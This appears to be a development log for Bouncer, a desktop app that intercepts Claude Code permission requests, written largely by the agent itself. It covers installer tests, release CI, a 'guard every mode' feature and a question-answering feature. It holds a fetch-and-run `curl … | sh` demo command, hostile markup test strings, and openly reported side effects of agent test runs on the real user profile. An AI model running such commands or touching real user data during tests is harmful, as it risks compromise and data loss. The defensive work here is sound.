  WebView2 folder; our step adds `%APPDATA%\Bouncer`, only when ticked and
  never in an update. The one exception to "one wipe path" (U9, W7).
- Upgrades never ask (Charan's review of #33). Tauri's installer runs the
  previous uninstaller itself when the version changes ("uninstall before
  installing", its reinstall page) with `_?=<install dir>` appended, and
  NSIS then runs that uninstaller in place, from the install folder. A
  person's uninstall (Settings > Apps) starts the uninstaller without it, so
  NSIS first copies it to `%TEMP%\~nsuN.tmp\Un.exe` and runs the copy (seen
  in the c-5 run). Our step asks only when the uninstaller does not sit
  beside `bouncer-app.exe` (`$EXEDIR`), plus not /UPDATE, silent or passive.
  The main program's name is pinned by a test. "No" stays the default.
  Proven by reading Tauri 2.12.1's template and NSIS's documented `_?=`;
  the upgrade run itself is in the disposable test below.
- Tauri's uninstaller also deletes a `Run` value named `Bouncer`, i.e. our
  autostart (c-3).

Check on this PC (2026-10-13; Charan asked for it). This Claude Code runs
inside the Claude desktop app, which is an MSIX package: Windows sends its
child processes' writes under `AppData` to the package's own storage
(`Packages\Claude_…\LocalCache`), registry writes too. So the install landed
there, not in the real profile; the release's real-desktop install is a
Phase 9 hand check. Found because the redirected folders also grant the
package's capability SID full control, and Bouncer's trust check (rightly)
refused that history folder and rules file: fail safe, not a bug.

| Step | Result |
| --- | --- |
| Install (`/S`) | Exit 0, no admin prompt; the four files; uninstall entry; Start menu shortcut |
| Use | Hooks installed with the installed `bouncer.exe` into a scratch `CLAUDE_CONFIG_DIR`; its command is `%LOCALAPPDATA%\Bouncer\bouncer-hook.exe`; a permission request through it waited on a card for 100 s and printed nothing (timed out unanswered) |
| Install over itself, app running | The app was closed; one uninstall entry; `settings.json` unchanged; hook path valid; a request waited on a card again |
| Uninstall, box unticked (first build) | Console with the diff → `y` → backup, hooks removed, `settings.json` byte for byte; files, entry, shortcut gone; `%APPDATA%\Bouncer` and the WebView2 folder kept |
| Uninstall, box ticked (final build) | The why right above `[y/N]`; `y` → backup, `settings.json` byte for byte; `%APPDATA%\Bouncer` and the WebView2 folder gone; other folders untouched |
| Real disk and registry (checked from outside the container) | No `Bouncer` program folder, no uninstall key, no `Run` value, no test keys |

The uninstaller was driven without mouse or keys: UI Automation found its
window, the box and buttons got `BM_SETCHECK` / `WM_COMMAND`, and the
console's answer was written into that console's input only.

One side effect, repaired: the ticked uninstall deleted
`%LOCALAPPDATA%\io.github.charanp11.bouncer` (the WebView2 folder of the
same app ID, which Charan's dev app also uses) in the real profile. It had
been copied first and was restored from outside the container (765 files,
55.5 MB; 10 long-path cache files didn't copy and are rebuilt by WebView2).
The dev app and an installed Bouncer share that folder because they share
the identifier: a real user has only one.

**c-5 review fixes (Charan, 2026-10-13).**

1. Dev builds share nothing with an installed Bouncer. `bouncer_relay::NAME`
   is `Bouncer-dev` in debug builds and `Bouncer` in release builds; it
   names the pipe (`\\.\pipe\bouncer-dev-<SID>`) or socket
   (`~/Library/Application Support/Bouncer-dev/bouncer.sock`), the data
   folder (`%APPDATA%\Bouncer-dev`: rules, preferences, history, chat) and
   the autostart value. The identifier: `tauri.conf.json` (dev, tests,
   smoke) is `io.github.charanp11.bouncer.dev`, so its own WebView2 folder;
   `tauri.release.json` (only the installer build) sets
   `io.github.charanp11.bouncer`. Tests: the app's
   `dev_and_release_builds_share_nothing` (identifiers, data folder, pipe)
   and the relay's `dev_and_release_builds_have_their_own_names`, which CI
   also runs in a release build. The macOS smoke test uses the dev folder.
   Charan's dev app keeps its playground rules (`BOUNCER_RULES`); its
   WebView2 data starts fresh in the `.dev` folder (nothing of Bouncer's
   lives there; settings are in `preferences.json`).
2. Upgrades never offer to remove hooks: see "Upgrades never ask" above.
3. New standing rule (`CLAUDE.md`): no uninstall, wipe or delete step that
   can reach Charan's real profile; destructive tests only in scratch paths
   or a disposable environment.
4. Windows Sandbox: not on this PC. Windows 11 Home Single Language
   (`CoreSingleLanguage`, build 26100); Sandbox needs Pro, Enterprise or
   Education; `WindowsSandbox.exe` isn't there. The disposable environment
   is GitHub's `windows-latest` runner (a fresh VM per job), with c-6:

   | Step (CI job `installer`, after the release build) | Expected |
   | --- | --- |
   | Install `setup.exe /S` | Exit 0, no elevation; four files in `%LOCALAPPDATA%\Bouncer`, uninstall entry, Start menu shortcut |
   | Hooks with the installed `bouncer.exe` into `$CLAUDE_CONFIG_DIR` | Points at the installed `bouncer-hook.exe` |
   | Use: a permission request through that hook | Waits on a card (still running after 10 s), then stopped |
   | Autostart: `Run` value written and read back, then removed | Only our value; uninstall also clears it |
   | Upgrade: a second build with a higher version, interactive, "uninstall before installing" (driven with UI Automation) | Our console never opens; hooks and path kept |
   | Uninstall from the uninstaller, box unticked, `y` in the console | Diff shown, backup, `settings.json` byte for byte; data kept |
   | Reinstall, uninstall with the box ticked | `%APPDATA%\Bouncer` and the WebView2 folder gone |

   The same steps are Charan's hand check on a real desktop (TESTS, Phase 9
   hand checks), since the runner isn't his machine.

**c-6: Release workflow (2026-10-13).** `.github/workflows/release.yml`,
on a pushed tag `v*.*.*` only.

| Job | What | Permissions |
| --- | --- | --- |
| `version` | `scripts/version.mjs tag`: vX.Y.Z and 0.7.0 or later, else it stops (old v0.5.x / v0.6.x tags never get further) | contents: read |
| `checks` | `ci.yml` itself (now also `workflow_call`): fmt, clippy, tests, check-tests on Windows and macOS, deny, npm audit, gitleaks | contents: read |
| `installer-test` | `installer.yml`: the disposable test below | contents: read |
| `build` | Clean (no cache) on windows-latest: `version.mjs set` → `bundle.mjs` → `version.mjs check` (crates, package.json, tauri.conf.json and the installer's name agree); the signing slot (commented); `SHA256SUMS.txt`; uploaded as an artifact | contents: read |
| `release` | Checksums re-checked; `actions/attest-build-provenance` on the installer; notes (how to verify the SHA-256 and the attestation, the SmartScreen line, changes since the last tag); `gh release create --draft --verify-tag` | contents, id-token, attestations: write (the only writer) |

New actions are GitHub's own, pinned by SHA to releases at least two weeks
old: `upload-artifact` v7.0.1, `download-artifact` v8.0.1,
`attest-build-provenance` v4.2.2. No third-party ones. Version: plain
X.Y.Z only (the installer needs numbers), stamped at build time, never
committed: the repo stays at 0.0.0.

`installer.yml` (the disposable test from the c-5 review, item 4): on PRs
that touch the installer, from the release workflow, and by hand. Builds
this commit twice, as 0.0.1 and 0.0.2, on a fresh windows-latest runner,
then `scripts/installer-test.ps1` (refuses nothing, so never run it on a
real profile): install; hooks with the installed `bouncer.exe` into a
scratch `CLAUDE_CONFIG_DIR`; a card through the installed hook; Start with
Windows on and off through Settings (Ctrl+Alt+B, then UI Automation in the
WebView); the upgrade driven through its pages with "Uninstall before
installing" ticked while a watcher checks `bouncer.exe` never runs;
uninstall unticked (console `y`, `settings.json` byte for byte, data
kept); reinstall, uninstall ticked (data gone). Results land in the job
summary. TESTS W9, W10. `check-tests` now also accepts a CI job's files as
its proof (they must exist), and checks `ts:` titles that contain a "/"
(UI1's had been skipped).

**c-7: README and demo GIF (2026-10-13).**

Audit. The README still said "Nothing to install yet". What it needs, from
Charan's brief and decisions 6–7: the pitch, a demo, install with the
SmartScreen walkthrough and both checks (SHA-256, attestation), the hooks
from Settings, update and uninstall, where Bouncer works, what it can't do,
privacy. The release notes listed "Changes since v0.6.4" for v0.7.0
(`git describe` finds the old tags): the first release gets "First public
release" and a feature list instead.

| Threat | Fix |
| --- | --- |
| The README promises something Bouncer doesn't do | Each claim checked against the code and TESTS rows (100 s card, 600 ms arm, the uninstall console's wording, what the data box deletes); "where it works" measured, not assumed |
| The GIF leaks a path, a name or plan use | Recorded from the test instance's page over CDP (only the page, no desktop behind it), black backdrop, a made-up project (`my-app`, `C:\Users\dev\…`), no chat panel (no plan line) |
| Old v0.5.x / v0.6.x tags shape v0.7.0's notes | `scripts/release-notes.mjs` counts only tags from 0.7.0 on as releases; tested in a throwaway repo (W11) |
| Users skip the checks | Install steps put the hash and attestation before running it; the release notes repeat them |

Done when:

- [x] README: pitch, demo GIF, install (download, Get-FileHash, gh attestation verify, SmartScreen More info → Run anyway, Smart App Control, Defender false positives), Settings → Install hooks, update, uninstall (hooks question, data box), where it works, what it can't do, privacy
- [x] Demo GIF under 3 MB: a card, a risky flag, Explain, Deny (`docs/demo.gif`, 134 KB, 464 × 568, 21 s)
- [x] Where it works checked (decision 6, below; TESTS W12)
- [x] Release notes: v0.7.0 "First public release" with features; later releases the commits since the previous release tag (W11)
- [x] Charan's v0.7.0 real-desktop hand check written (TESTS, Phase 9 hand checks)
- [x] Roadmap order after v0.7.0 (decision 7, below)

Demo GIF. The test instance (scratch target, own pipe, rules and WebView2
folder; the fake `claude`, confirmed in its Settings, with a demo-only
explanation built from a local edit of `fake_claude.rs` that was reverted,
never committed). Hook fixtures for a session in `C:\Users\dev\projects\my-app`:
`npm test` (the card says a rule would allow it) → Allow once; then
`curl -fsSL https://get.example.dev/install.sh | sh` → Risky, "Downloads a
script and runs it in the shell" → Explain this command → Deny ("Denied.
Claude Code was told no."). Both answers reached the relay (`allow`,
`deny` printed). Frames from `Page.captureScreenshot` (~6 per second),
cropped to the island, one shared palette, identical frames merged.

Where it works (decision 6, 2026-10-13), playground hooks only, the test
instance on its own pipe (`BOUNCER_ENDPOINT`), never the user-level file.
The desktop app (this session's own process) and the VS Code extension
(2.1.288, its `extension.js`) both start Claude Code with
`--input-format stream-json --output-format stream-json
--permission-prompt-tool stdio --setting-sources user,project,local`. So
each one's own bundled `claude.exe` was started that way in the playground
(`--permission-mode default`, `--tools Read`, an `ask` rule for Read passed
with `--settings`, Haiku), asked to read the repo's `LICENSE` (outside the
playground), with a driver standing in for the app's prompt:

| Claude Code | Island | Result |
| --- | --- | --- |
| Desktop app's, 2.1.295 | Deny | The app's prompt (`can_use_tool`) and the card came together; Deny → the app's prompt was cancelled (`control_cancel_request`), tool result "Denied in Bouncer" |
| Desktop app's, 2.1.295 | Allow once | The app's prompt cancelled; the file was read |
| VS Code extension's, 2.1.288 | Deny | As the desktop app's |
| VS Code extension's, 2.1.288 | Allow once | As the desktop app's |
| Desktop app's, 2.1.295 | (none; the app answered no) | The tool was denied; the card stayed until the turn ended (Stop), then left |

Every hook fired (SessionStart, UserPromptSubmit, PreToolUse,
PermissionRequest, Stop, SessionEnd: `bouncer-playground/recorded`
514–519). The terminal is what every earlier hand check used. Not checked:
the apps' own windows (the hosts' launch was reproduced, not their UI); the
hand check below has an optional step for that. Claude Code on the web runs
in the cloud: its hooks can't reach this PC. Found on the way: reads
outside the project weren't prompted in 2.1.295's default mode (hence the
`ask` rule), and Claude Code's own scratch folder is pre-allowed.

Permission modes (2026-10-13, after the draft; Charan's review). Bouncer
only sees what Claude Code asks. Checked the same way as above (the
desktop app's Claude Code 2.1.295, stream-json, playground hooks, test
instance, `--tools Bash`): in `acceptEdits`, `mkdir c7-accept-edits-check`
ran with no prompt and no card (the empty folder was removed after);
`node -e "console.log(1)"` asked, the card came with Explain, and island
Deny reached Claude Code. `bypassPermissions` never asks (Claude Code's
definition); `auto` asks rarely (Phase 1's note, and the hand check's auto
session showed no card). README "What it can't do" and the v0.7.0 draft's
notes say so ("Known limit"). Guarding every mode is roadmap c3 (audit
first).

- [x] Known limit in the README and the v0.7.0 draft notes, from the check above

Manual checks (Charan, 2026-10-13, Claude Code 2.1.295, Windows, the
v0.7.0 draft's installer, his own desktop; TESTS, Phase 9 hand checks):

- Passed: install, SmartScreen (More info → Run anyway), hooks from
  Settings, the island picked up a real session, chat, Ctrl+Alt+B, Start
  with Windows, uninstall with the hooks removed (the console's diff and
  "Answer N to keep them" above `[y/N]`).
- Skipped: reinstall (CI's installer test, W10).
- Not run: step 5 (risky card + Explain + Deny; Charan, 2026-10-14).
  Not reported: the hash check and a card answered from a real session.
  Covered by CI (A1, A8, E1–E8) and the c-7 test-instance runs.
- Found on the way, not Bouncer: this repo's own `.claude/settings.json`
  had `attribution.commit` / `.pr` as `false`; Claude Code 2.1.295 wants
  strings (`""`) and stops at a settings error before the session starts,
  so no hooks fire there until it's fixed. The auto-mode session showed in
  the island with no card (Known limit above).

Roadmap after v0.7.0 (decision 7). One feature per release:

| Release | What | Roadmap item |
| --- | --- | --- |
| v0.8 | Answer Claude Code's questions in the island | c2 |
| v0.9 | File drop | d (Phase 7) |
| then | Other agents, one per release | h |
| v0.13 | Ask about this session | f (6d), done: "Roadmap f" |
| now | Mac release | g |
| then | Music | e (Phase 8) |
| optional | Linux | i |

**c3: guard every mode (2026-10-14).**

Audit. Bouncer only sees what Claude Code asks (README, "Known limit"): in
`bypassPermissions` nothing is asked, in `auto` little, in `acceptEdits`
not edits or file commands. Since 2.1.283, auto is the starting mode for
terminal and VS Code sessions. Claude Code's hooks reference: a PreToolUse
hook may return `permissionDecision` `allow` / `deny` / `ask` / `defer`;
"ask" prompts the user; precedence among hooks is deny > defer > ask >
allow; ask "also forces a permission prompt in auto mode". Nothing on
bypass, so it was measured (Claude Code 2.1.295, the desktop app's
`claude.exe` started stream-json with `--permission-prompt-tool stdio`,
playground hooks, the test instance, a throwaway PreToolUse hook that
always says "ask", passed with `--settings` only; `node -e
"console.log(1)"`):

| Mode | Hook says "ask" | No hook |
| --- | --- | --- |
| default | prompt, Bouncer's card, island Deny reached Claude Code | prompt |
| auto | the same | — |
| acceptEdits | the same | — |
| bypassPermissions | the same | ran, unasked |
| `claude -p`, bypassPermissions | refused at once, no prompt, no card (Allow or Deny made no difference) | — |
| `claude -p`, default | — | prompt → card → island Allow ran it |

So an "ask" from our PreToolUse hook brings the card back in every mode,
but in a `-p` run it is a refusal. The hook input has no field that tells
a `-p` run apart (PreToolUse and SessionStart payloads compared:
`effort`, `permission_mode`, `prompt_id`, `scratchpad_dir`, `tool_name`,
`tool_use_id`, `source`); environment variables aren't used (VS Code and
the desktop app may share them).

Decisions (Charan, 2026-10-14):

1. Skip `dontAsk` (`permission_mode`): there, anything that would prompt
   is denied, so "ask" would be Bouncer denying. `-p` can't be told apart:
   bypass stays in, and with the switch on a risky command in a `-p` run is
   refused instead of run (documented in the switch's text and the README).
2. An opt-in Settings switch, off by default, whose text says exactly what
   it changes.
3. Risky requests only (a risk reason, as the card's red flag), not
   compound / unparseable ones.
4. A terminal hand check (dev build, playground) before the release.
5. "ask" only when Bouncer is running and the request is risky; otherwise
   nothing is printed, as today. Never "deny", never "allow".

Found while measuring (Claude): in `default` and `plan` Claude Code
prompts anyway, and in a default-mode `-p` run our "ask" would turn
today's card into a refusal. So "ask" is returned only in `auto`,
`acceptEdits` and `bypassPermissions`: the modes where Claude Code
wouldn't ask by itself. Any other or unknown mode prints nothing.

Design:

- The switch is policy, so it lives in `rules.toml` beside `mode`
  (`guard = true`; missing = off), written by Settings like the auto-allow
  switch (checked, atomic, reloaded, shown like any edit). Not
  `preferences.json` ("never security policy").
- `Event` keeps `permission_mode`. The desk answers a PreToolUse with
  `Ask` only if: guard on, not paused, the mode is one of the three, and
  core's check gives at least one risk reason. It records the event as
  before; the card comes from the PermissionRequest that follows.
- Wire: for a PreToolUse the server may write exactly `ask`; allow / deny
  stay for PermissionRequest only. The relay prints the documented
  PreToolUse JSON (`permissionDecision: "ask"`, a fixed reason) only for
  exactly `ask` on a PreToolUse, inside the existing 2 s fire-and-forget
  budget; anything else, late or missing prints nothing.

| Threat | Fix |
| --- | --- |
| The guard approves something | The relay can only print "ask" for a PreToolUse; allow / deny are still PermissionRequest-only, and the desk's PreToolUse path returns only `Ask` or nothing (tested on both ends) |
| The guard denies on its own | Never "deny"; `dontAsk` skipped; `-p` refusal is the one documented exception, behind the opt-in switch |
| Bouncer closed, paused, slow or confused blocks or changes Claude Code | No answer in 2 s, app absent, paused, guard off, unknown mode, parse error: nothing printed, as today |
| Agent text in the reason Claude Code shows | The reason is a fixed string in the relay; the card shows core's fixed risk clauses |
| A broken or older rules file | `guard` is a known key; a wrong type is a refused file (built-in rules, guard off), like a bad `mode` |
| The switch turned on behind the user's back | It only adds prompts; any change to `rules.toml` is shown in the island ("Rules changed") |
| More prompts than wanted in default mode | Not touched: "ask" only in auto, acceptEdits, bypass |

Done when:

- [x] `rules.toml` `guard` (missing = off), parsed and written (`set_guard`); Settings switch, off by default, with what it changes (prototype v0.27) (G1)
- [x] The desk asks only for risky PreToolUse requests in auto / acceptEdits / bypassPermissions, guard on, not paused; nothing otherwise (G2)
- [x] The wire and the relay: exactly `ask` on a PreToolUse prints the documented JSON; nothing else ever does; allow / deny unchanged (G3)
- [x] TESTS rows (unit, integration through the real relay); README and the "Known limit" updated
- [x] Test instance: a real Claude Code (playground hooks) in bypass, auto and acceptEdits shows the card for a risky command with the switch on, and runs unasked with it off (G4, below)
- [x] Charan's terminal hand check written (dev build, playground; TESTS, hand checks)

Implemented. Core: `Rules::guard`, `rules::set_guard` (the mode
switch's line rewrite, shared as `set_top`), `Event::mode`
(`permission_mode`), `ipc::Decision::Ask` (sent only for a PreToolUse),
`Desk::set_guard` and `State::guards`; "Rules changed: guard on / off".
Relay: `guard_json`, a fixed reason ("Bouncer flagged this request as
risky (Guard every mode)."). App: `set_guard` (a bool), granted to the
page and listed in the strict-commands test. Page: the row after
Auto-allow; its hint wraps (`.hint.wrap`, also in the prototype) because a
one-line hint cut it off with "…" (seen on the test instance).

Verify (2026-10-14, test instance from this branch, release-style page;
the desktop app's Claude Code 2.1.295, stream-json with
`--permission-prompt-tool stdio`, playground hooks plus this branch's
relay as a PreToolUse hook passed with `--settings`; `sh -c 'echo
guard-test'`, risky: "runs a command hidden inside a string"):

| Case | Result |
| --- | --- |
| Settings, scratch rules file from before the guard | Row "Guard every mode · Off" after Auto-allow, hint in full; On → one line `guard = true` added above the first table, switch On |
| Guard on: bypassPermissions, auto, acceptEdits | Each: Claude Code's prompt and the Risky card; island Deny → "Denied in Bouncer" |
| Guard on, bypass, `echo guard-safe` | Ran, no prompt, no card |
| Guard off (page switch, `guard = false`), bypass | The risky command ran unasked (as v0.7.0) |
| Guard on, `claude -p`, bypass | Risky: refused, Claude said the Bouncer guard blocked it; safe: ran |

**c2: answer Claude Code's questions in the island (2026-10-14).**

Audit. Claude Code's hooks reference: `AskUserQuestion` and `ExitPlanMode`
"require user interaction"; a hook answers them with "allow" together with
`updatedInput` ("allow" alone is not enough). For a question, `updatedInput`
echoes the original `questions` and adds `answers`: question text → chosen
label, several labels joined with ", ". For a plan, Claude Code injects
`plan` (Markdown) and `planFilePath` into the input the hooks get.

Measured (2026-10-14; a throwaway hook passed with `--settings` in the
playground, MCP off; the desktop app's Claude Code 2.1.295 and VS Code's
2.1.288 started as their apps start them (stream-json, prompts over stdio,
a driver that never answers unless told to), and the terminal, 2.1.295,
auto-updated to 2.1.299 during the run):

| | default | plan | acceptEdits | auto | bypass | dontAsk |
| --- | --- | --- | --- | --- | --- | --- |
| PermissionRequest fires for the question / plan | yes | yes | yes | yes | yes | no: Claude Code denies it itself |
| Hook's answer reached Claude (desktop's) | ✓ | ✓ | ✓ | ✓ | ✓ | — |
| VS Code's | ✓ | ✓ | — | 2.1.288 started it as default | ✓ | — |
| Terminal | ✓ | ✓ | ✓ | ✓ | not run (its warning needs accepting) | denied, as above |

- PermissionRequest with allow + `updatedInput`: answered ("Blue"); one
  pick, several picks ("Red, Blue"), two questions and a typed free-text
  answer all reached Claude. A **partial** answer (one of two questions)
  was accepted without a word. "Allow" without `answers` did nothing (the
  question stayed open); "deny" gave Claude an error with our message.
- ExitPlanMode: the hook got the plan text and its path. A plain approval
  left plan mode for `default`; a `setMode` entry could switch to
  `acceptEdits`. A denial reached Claude with our message.
- Timing: with PermissionRequest the terminal shows the question / plan
  dialog **while the hook waits**; a hook answering after 20 s closed it
  ("Allowed by PermissionRequest hook"). In the stream-json hosts, when the
  app answered first, the hook's later answer was dropped (first answer
  wins). A PreToolUse hook blocks: nothing is shown ("running PreToolUse
  hook · 11s") until it returns. So PermissionRequest only.
- Not checked by Claude: answering in the terminal first while a card
  waits (no keystrokes into the terminal), bypass in the terminal, the
  apps' own windows. The first two are in Charan's hand check (TESTS Q9).
- Side effects of the audit runs (Charan, 2026-10-14): a Haiku run tried
  the claude.ai Slack connector (unanswered, nothing sent); a plan landed
  in `~/.claude/plans` (`plansDirectory` via `--settings` was ignored;
  Charan deleted it). Since then every run uses `--strict-mcp-config`, and
  nothing may write into the real `~/.claude`. Measured after: even a
  stream-json run with `--no-session-persistence`, no Write tool and
  `--strict-mcp-config` rewrites `~/.claude/.credentials.json` and
  `~/.claude.json` at start; terminal runs save transcripts. So real runs
  wait for Charan's choice of a way (open item); c2 is verified with
  fixtures through the real relay, the test instance and the page.

Decisions (Charan, 2026-10-14):

1. Listed options only; free text stays in the terminal.
2. A plan: "Approve" and "Keep planning" only; never change the session's
   mode. Keep planning = deny with fixed text, nothing from the page.
3. A multi-select question with a label containing ", " gets no card.
4. Rules (auto mode), the guard and observe mode never answer a question
   or a plan; only a click does. Paused: no card.
5. Answered in the terminal or the app first: the card leaves as soon as
   Claude Code moves on, and a late click sends nothing.
6. No keyboard shortcut answers. Question, option and plan text are
   hostile: `textContent`, hidden characters shown, plans through the
   roadmap-a Markdown renderer. Too big to forward: no card.

Design:

- Wire: for a PermissionRequest of `AskUserQuestion` the server may write
  `answer <picks>` (per question, comma-separated 0-based option numbers;
  questions separated by `;`, e.g. `answer 0;1,2`); for `ExitPlanMode`,
  `approve` or `keep`. `allow` / `deny` stay for every other tool; a
  question never gets them, and nothing else gets these.
- Relay: keeps the `tool_input` it read and builds `updatedInput` from it:
  the original input plus `answers` (labels looked up by number), or the
  original input for `approve`; `keep` is a deny with a fixed message. A
  shape it doesn't accept (shared check, `bouncer_relay::questions`: 1–4
  questions, unique non-empty texts, 2–4 options with unique non-empty
  labels, `multiSelect` a bool or absent, no ", " in a multi-select's
  labels, no `answers` already), a number out of range, a missing or
  doubled pick, several picks for a single-select, or anything unknown:
  nothing is printed, the terminal keeps asking.
- Desk: a question / plan PermissionRequest, not paused, with a shape the
  shared check accepts, gets a card of its own kind (no rules check, no
  "would", no offer); anything else stays "question in the terminal" as
  before. `answer(id, picks)` and `plan(id, approve)`: single-use IDs;
  answering and approving arm after 600 ms like Allow; picks are checked
  against the stored questions; `decide` and `always` refuse these cards.
  The card leaves when its relay hangs up (Claude Code moved on) or the
  turn moves on, as every card does.
- Page: the question card shows each question (header, text, options with
  descriptions, one or several picks) and "Send answer", armed 600 ms and
  only once every question has a pick; the plan card shows the plan
  (Markdown, scrolls) with "Keep planning" and "Approve plan" (armed). The
  page sends only the request ID and option numbers, or approve / keep.
  Enter never sends (armed buttons are `.btn.allow`); focus arrives on
  the first option (a pick only selects) or on Keep planning, never on a
  button that sends an answer.

| Threat | Fix |
| --- | --- |
| The page (or a compromised page) answers with text of its own, or changes the question | The page sends numbers or approve / keep; the relay builds `updatedInput` from its own copy of the input; the backend checks numbers against the stored questions; tested on both ends |
| Bouncer picks an answer by itself | No rule, the guard, observe mode or a timeout ever answers; only `answer` / `plan` from a click on that card's ID (tested) |
| A plain "allow" / "deny" for a question, or "answer" for a command | The wire sends each word only for its tool; the relay accepts each only for its tool (tested both ends) |
| A partial answer that Claude Code accepts silently | Send arms only when every question has a pick; the backend and the relay refuse a missing pick |
| Ambiguous answers (", " in a multi-select label, two options or questions with the same text) | No card; the relay prints nothing for them |
| A late click after the terminal / app answered | The card leaves when the relay hangs up or the turn moves on; its ID is then unknown and nothing is sent |
| Bouncer closed, paused or slow | The terminal / app already shows the question while the hook waits; paused queues nothing; the app gives up before the relay's budget |
| Hostile question / option / plan text (markup, bidi, zero-width) | `visible()` in the backend, `textContent` and red tags in the page, the roadmap-a renderer for plans (links never clickable) |
| A question too big | The relay drops events over 1 MB whole (no card); the page scrolls long text, never cuts it |
| Approving a plan changes the session's mode | Never: no `updatedPermissions` |
| A keystroke answers | Enter is stopped on armed buttons; arrival focus never on Send / Approve; no shortcut answers |

Done when:

- [x] Shared shape check and answer builder in the relay library; relay prints answers / approve / keep only for their tool, built from its own input; anything odd prints nothing (Q1, Q2)
- [x] Wire: `answer` / `approve` / `keep` only for their tool's PermissionRequest; `allow` / `deny` never for them (Q3)
- [x] Desk: question and plan cards (not paused, accepted shape); never answered by rules, guard or observe mode; `answer` / `plan` single-use, armed, checked; `decide` / `always` refuse them; leaves when answered elsewhere (Q4, Q5, Q6)
- [x] App: `answer` and `plan` commands, granted to the page, listed in the strict-commands test (Q7)
- [x] Prototype v0.28: Question and Plan states and their rule; the page built to it (Q8)
- [x] Correction 13 and TESTS A10 updated; TESTS rows Q1–Q9; README
- [x] Test instance: question and plan payloads through the real relay, answered from the page; late click sends nothing (real runs of Claude Code wait for Charan's way to keep `~/.claude` untouched)
- [x] Charan's hand check written: terminal answer first while a card waits; bypass in the terminal (TESTS hand check 5, Q9)

Implemented. Relay library: `questions` (`questions`, `picks`,
`picks_line`, `answered`), shared with core. Relay: keeps the trimmed
event; `decision_json(answer, tool, input)` prints each word only for its
tool; `KEEP_PLANNING` is fixed text. Core: `Decision::Answer(picks)` /
`Decision::Plan(bool)`, written as `answer <picks>` / `approve` / `keep`
only for their tool; `Kind` per card (permission, question, plan),
`Desk::answer` / `Desk::plan`, `pending(id, kind)` so `decide` / `always`
refuse the new cards; the guard skips both tools; the view adds `kind`,
`questions`, `plan`. Rules can't name these tools anyway (`tool` takes file
tools only). App: `answer`, `plan`. Page: `questionParts` / `planParts`
(prototype v0.28), picks in `src/questions.ts`, plans through the chat's
Markdown renderer (`answerInto`), arrival focus by kind (`arrivalFocus`).
No new dependency.

Verify (2026-10-14, test instance from this branch: scratch target,
release-style page, its own pipe, rules and WebView2 folder; payloads in
the shape Claude Code 2.1.295 sent in the audit, through the branch's
relay; the page driven over CDP):

| Case | Result |
| --- | --- |
| Two questions (one multi-select) | Question card as the prototype; Send greyed until both had a pick; picks [0] and [0, 2] → relay printed allow with the input plus `answers` "Option numbers only" / "Unit, Page" |
| Hostile question (`<img onerror>`, `<script>`, RLO, zero-width) | All as text; no element made; U+202E / U+202C / U+200B as red tags |
| Keyboard arriving with a card up | Question: the first option; plan: Keep planning |
| Relay stopped with the card up (answered elsewhere) | Card gone; a late `answer` refused ("unknown or already answered request"); nothing printed |
| Plan with Markdown, a link and RLO | Rendered from text, link as text, red tags; Approve plan → allow with the input exactly as it came |
| Plan with no text | "No plan text was sent. Read it in the terminal."; Keep planning → deny "Not approved in Bouncer: keep planning." |
| A question with no options | Relay done in 108 ms, nothing printed, no card; pill "Needs you · question in the terminal" |

Real runs (2026-10-14, after Charan's go-ahead). Every run: the test
config folder (`CLAUDE_CONFIG_DIR=%USERPROFILE%\bouncer-test-claude`,
Charan's one-time login), `--strict-mcp-config`, the playground's own
hooks (`--setting-sources project,local`; the branch's relay in
`target\debug`, pointed at the test instance's pipe), Haiku, and an
environment with none of the calling session's `CLAUDE*` / `ANTHROPIC*`
variables. The real `~/.claude` was checked untouched by the runs
(timestamps; the only changes since 22:20 are this Claude Code session's
own, from before the first run). Stream-json as the desktop app and VS Code
start Claude Code, the island answered over CDP:

| Case | Claude Code | Result |
| --- | --- | --- |
| Single pick (Blue) | desktop's 2.1.295 | The app's own prompt cancelled; Claude got "Blue" |
| Multi pick (Red, Blue) | desktop's 2.1.295 | Claude got "Red, Blue" |
| Two questions | desktop's 2.1.295 | Claude got "Blue" and "Small" |
| Plan, Approve plan | desktop's 2.1.295 | "User has approved your plan", the plan as written |
| Plan, Keep planning | desktop's 2.1.295 | Tool error "Not approved in Bouncer: keep planning." |
| Question answered in the app first (3 s) | desktop's 2.1.295 | Claude got the app's "Red"; the card left; a late `answer` refused |
| Plan approved in the app first | desktop's 2.1.295 | Approved by the app; the card left; a late `plan` refused |
| Single pick | VS Code's 2.1.288 | Claude got "Red" |

Found by the real runs and fixed (`6ccc0aa`): when the desktop app's or
VS Code's own prompt answers first, Claude Code doesn't stop the hook, and
the tool's PostToolUse carries a different input (a question's with
`answers` added; a plan's the model's own `{}`), so the card stayed up until
the turn ended. A question or plan card now leaves on its session's
PostToolUse / PostToolUseFailure of the same tool (Q6).

Hand checks 4 and 5 (2026-10-14), driven by Claude, not by hand: the
terminal's Claude Code 2.1.299 run interactively through a Windows pseudo
console (ConPTY, a scratch Python driver typing keys), the same test setup
as above, the test instance answered over CDP; what Claude Code did read
from the playground's recorded hook events. Bypass's warning and the
playground's folder trust were accepted in the test config folder.

| Step | Result |
| --- | --- |
| 4.1 Guard every mode on (Settings) | `guard = true` in the test rules file; the hint in full |
| 4.2 Bypass, `sh -c 'echo guard-test'` | Claude Code's prompt with the guard's reason and the Risky card ("Runs a command hidden inside a string."); island Deny: it didn't run |
| 4.3 Bypass, `echo guard-safe` | Ran (stdout "guard-safe"); no PermissionRequest, no card |
| 4.4 Auto mode, the risky command | Prompt and card; island Allow once: it ran ("guard-test") |
| 4.5 Accept edits, the risky command | Prompt and card; Yes in the terminal: it ran; the card left |
| 4.6 Guard off, bypass | `guard = false`; it ran unasked, no PermissionRequest, no card |
| 5.1 Question, default mode | Question in the terminal and the card; island Blue → Claude "GOT=Blue" |
| 5.2 Answered in the terminal first (Red) | The card was gone at the first check; a late `answer` refused; Claude "GOT=Red" |
| 5.3a Plan, Keep planning in the island | Claude was told to keep planning |
| 5.3b Plan, Approve plan in the island | Approved. The session went back to the mode it had before plan mode: accept edits (reached by Shift+Tab manual → accept edits → plan); started in plan mode, manual. Bouncer sets no mode; the terminal's own first option would have chosen auto |
| 5.4 Bypass mode in the terminal | The card; island Blue → Claude "GOT=Blue" |
| 5 step 5 (tray Pause) | Not driven (the tray menu); covered by Q6 / A10 tests |

Manual checks: the hand checks above were driven by Claude (pseudo console),
not by Charan; Claude Code 2.1.299 (terminal), 2026-10-14.

**Updater (2026-10-15, before v0.8.0).**

Audit (report and Charan's decisions, 2026-10-15). Tauri's official
updater plugin, `tauri-plugin-updater = "=2.13.3"` (2.14.0 was a day old),
